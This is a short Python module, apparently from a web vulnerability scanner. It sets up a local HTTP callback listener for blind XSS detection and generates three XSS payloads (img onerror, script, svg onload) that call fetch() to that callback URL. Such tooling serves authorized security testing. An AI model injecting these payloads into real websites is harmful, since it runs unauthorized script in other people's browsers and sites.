"""
Blind XSS 检测：使用外部平台或本地服务器接收回调
由于需要外部服务器，这里提供一个简单的 HTTP 服务器监听模块（仅供测试）
"""
import threading
import socket
import requests

class BlindXSSServer:
    def __init__(self, host="0.0.0.0", port=8888):
        self.host = host
        self.port = port
        self.received = []
        self.server = None

    def start(self):
        from http.server import HTTPServer, BaseHTTPRequestHandler
        class Handler(BaseHTTPRequestHandler):
            def log_message(self, format, *args):
                pass
            def do_GET(self):
                self.server.received.append(self.path)
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"OK")
        self.server = HTTPServer((self.host, self.port), Handler)
        self.server.received = self.received
        thread = threading.Thread(target=self.server.serve_forever, daemon=True)
        thread.start()
        return f"http://{self.host}:{self.port}/"

    def stop(self):
        if self.server:
            self.server.shutdown()

    def get_payloads(self, callback_url):
        """生成盲打 payload，将回调 URL 嵌入"""
        return [
            f"<img src=x onerror=fetch('{callback_url}?x=blind')>",
            f"<script>fetch('{callback_url}')</script>",
            f"<svg/onload=fetch('{callback_url}')>"
        ]